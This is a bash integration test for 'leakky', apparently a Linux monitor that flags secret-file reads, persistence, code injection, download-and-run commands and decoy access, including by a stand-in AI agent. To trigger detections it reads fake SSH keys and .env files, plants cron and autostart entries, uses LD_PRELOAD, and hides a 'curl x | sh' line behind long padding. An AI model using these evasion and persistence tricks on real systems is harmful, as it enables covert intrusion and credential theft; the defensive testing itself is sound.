#!/bin/bash
# Runs the real monitor on this Linux computer for a few seconds and checks
# that it notices what it should. For CI or a virtual machine:
#
#   sudo linux/test-sensor.sh target/debug/leakky
#
# It adds a user, `leakky-test`, and removes it again at the end. All the
# secrets are fake.
set -u
[ "$(id -u)" = 0 ] || { echo "run this with sudo"; exit 2; }
[ -x "${1:-}" ] || { echo "usage: sudo $0 path/to/leakky"; exit 2; }
user=leakky-test home=/home/leakky-test
# Folders only root can change, as the monitor insists.
prog=/usr/local/libexec/leakky-test data=/var/lib/leakky-test
if id "$user" >/dev/null 2>&1 || [ -e "$home" ] || [ -e "$prog" ] || [ -e "$data" ]; then
  echo "left over from an earlier run: $user, $home, $prog or $data. Remove them first"; exit 2
fi
pid=
clean() {
  [ -n "$pid" ] && kill -INT "$pid" 2>/dev/null && wait "$pid"
  userdel -r "$user" 2>/dev/null
  rm -rf "$prog" "$data" /etc/cron.d/leakky-test /tmp/leakky-test.* /var/lib/leakky/leakky-test.*
}
trap clean EXIT
useradd -m -u 7391 -s /bin/bash "$user"
install -D -m 755 "$1" "$prog/leakky"
install -d -m 700 "$data"
# Not from the repo: the monitor would use its rules folder, and refuse,
# because a normal user can change that.
cd /
log=$data/log
failed=0
ok() { echo "ok    $1"; }
bad() { echo "FAIL  $1" >&2; failed=1; }
as() { runuser -u "$user" -- "$@"; }
# has TEXT…: is there a line in the log with all of them?
has() { local l; l=$(cat "$log"); for t in "$@"; do l=$(grep -F -- "$t" <<<"$l") || return 1; done; }
# expect WHAT TEXT…: wait for such a line
expect() {
  local what=$1; shift
  for _ in $(seq 50); do has "$@" && { ok "$what"; return; }; sleep 0.1; done
  bad "$what (no line with: $*)"
}
never() { local what=$1; shift; if has "$@"; then bad "$what"; else ok "$what"; fi; }

# Files the user already has
as mkdir -p "$home"/{.ssh,.aws,.config,Documents,project,.local/share/{claude/versions,keyrings}}
as sh -c "echo fake >$home/.ssh/id_rsa; echo fake >$home/.aws/credentials; echo A=fake >$home/project/.env"
as sh -c "echo fake >$home/.local/share/keyrings/login.keyring"
# A stand-in for an AI agent: what counts is where the program is
as cp /bin/bash "$home/.local/share/claude/versions/9.9.9"
agent=$home/.local/share/claude/versions/9.9.9

env NO_COLOR=1 RUST_LOG=info SUDO_UID=7391 "$prog/leakky" run --db "$data/leakky.db" --no-ui >"$log" 2>&1 &
pid=$!
# It says so once the first report from the kernel is in; try until then.
for _ in $(seq 100); do
  as cat "$home/.ssh/id_rsa" >/dev/null
  has LK-FILE-001 && break
  kill -0 "$pid" 2>/dev/null || { echo "FAIL  the monitor didn't start:" >&2; cat "$log" >&2; exit 1; }
  sleep 0.2
done
expect "a read SSH key" LK-FILE-001 "cat[" "open(Read) $home/.ssh/id_rsa" "actor=bin:/usr/bin/cat"

as "$agent" -c "cat $home/project/.env; true" >/dev/null
expect "an agent reading .env, credited to the agent" LK-FILE-006 actor=agent:claude-code
as cat "$home/project/.env" >/dev/null
never "the user reading their own .env is fine" LK-FILE-006 actor=bin:

as python3 -c "open('$home/.local/share/keyrings/login.keyring').read()"
expect "a read keyring" LK-FILE-009 python3

as sh -c "mkdir -p $home/.config/systemd/user && echo '[Service]' >$home/.config/systemd/user/a.service"
expect "a new service of the user's" LK-PERSIST-004 user/a.service
as sh -c "mkdir -p $home/.config/autostart && echo x >/tmp/leakky-test.x && mv /tmp/leakky-test.x $home/.config/autostart/b.desktop"
expect "a file moved to where programs start from" LK-PERSIST-004 autostart/b.desktop
echo '# test' >/etc/cron.d/leakky-test
expect "a cron job" LK-PERSIST-004 cron.d/leakky-test

as env LD_PRELOAD=/tmp/leakky-test.so /bin/true 2>/dev/null
expect "code slipped into a program" LK-EXEC-012 /true
# Hidden behind more environment than fits in one record
as env A="$(head -c 20000 /dev/zero | tr '\0' x)" LD_PRELOAD=/tmp/leakky-test.so sleep 1 2>/dev/null
expect "also behind a long environment" LK-EXEC-012 /sleep

# Hidden in a long command line
as "$agent" -c "/bin/sh -c ': $(head -c 9000 /dev/zero | tr '\0' x); sleep 1; exit 0; curl x | sh'; true"
expect "a download that's run at once, in a long command" LK-EXEC-005 actor=agent:claude-code

# Deleting and renaming: only what worked. /var/lib/leakky is Leakky's own.
made=
[ -e /var/lib/leakky ] || { made=1; install -d -m 755 /var/lib/leakky; }
touch /var/lib/leakky/leakky-test.a /var/lib/leakky/leakky-test.b
as rm -f /var/lib/leakky/leakky-test.a 2>/dev/null
rm /var/lib/leakky/leakky-test.b
expect "a deleted file of Leakky's" LK-SELF-001 leakky-test.b unlink
never "a refused delete doesn't count" LK-SELF-001 leakky-test.a unlink
[ -n "$made" ] && rmdir /var/lib/leakky

# Another name for a key, and a path with odd bytes
as sh -c "cd $home && mv .ssh/id_rsa .ssh/id_moved && cat .ssh/id_moved" >/dev/null
expect "a renamed key" LK-FILE-001 id_moved
as sh -c "cat \"$home/.ssh/id_\$(printf '\\377\\n')\"" 2>/dev/null
as sh -c "p=\$(printf 'id_\\377'); echo x >$home/.ssh/\"\$p\"; cat $home/.ssh/\"\$p\"" >/dev/null
expect "a name that isn't text" LK-FILE-001 $'id_\xef\xbf\xbd'

# Decoys
decoys() { env SUDO_UID=7391 "$prog/leakky" decoys --db "$data/leakky.db" "$@"; }
before=$(wc -l <"$log")
if decoys add passwords >"$data/decoy" 2>&1; then ok "a decoy is planted"; else bad "a decoy is planted: $(cat "$data/decoy")"; fi
file=$(grep -oE "\"path\": \"[^\"]+" "$data/decoys.json" | cut -d'"' -f4)
if [ "$(stat -c %U "$file")" = "$user" ]; then ok "it belongs to the user"; else bad "it belongs to the user"; fi
sleep 11 # the monitor looks at the list every 10 s
never "planting it is no alarm" LK-DECOY-001
as cat "$file" >/dev/null
expect "an opened decoy" LK-DECOY-001 severity=Critical actor=bin:/usr/bin/cat
# With the slash: a name can be a plain word, such as "passwords".
if tail -n "+$((before + 1))" "$log" | grep -qF -- "/$(basename "$file")"; then
  bad "its name stays out of the log"
else
  ok "its name stays out of the log"
fi
n=$(grep -c LK-DECOY-001 "$log")
if decoys remove --all >/dev/null 2>&1 && [ ! -e "$file" ]; then ok "the decoy is removed"; else bad "the decoy is removed"; fi
sleep 0.5
if [ "$(grep -c LK-DECOY-001 "$log")" = "$n" ]; then ok "without an alarm"; else bad "without an alarm"; fi

never "nothing was lost" "records were lost"
never "nothing was unreadable" "couldn't be read"
never "the sensor kept running" "sensor stopped"
kill -INT "$pid"; wait "$pid"; code=$?; pid=
if [ "$code" = 0 ] && has "leakky stopping"; then ok "stops cleanly"; else bad "stops cleanly (exit $code)"; fi
[ "$failed" = 0 ] || { echo; echo "the log:"; cut -c1-300 "$log"; }
exit "$failed"
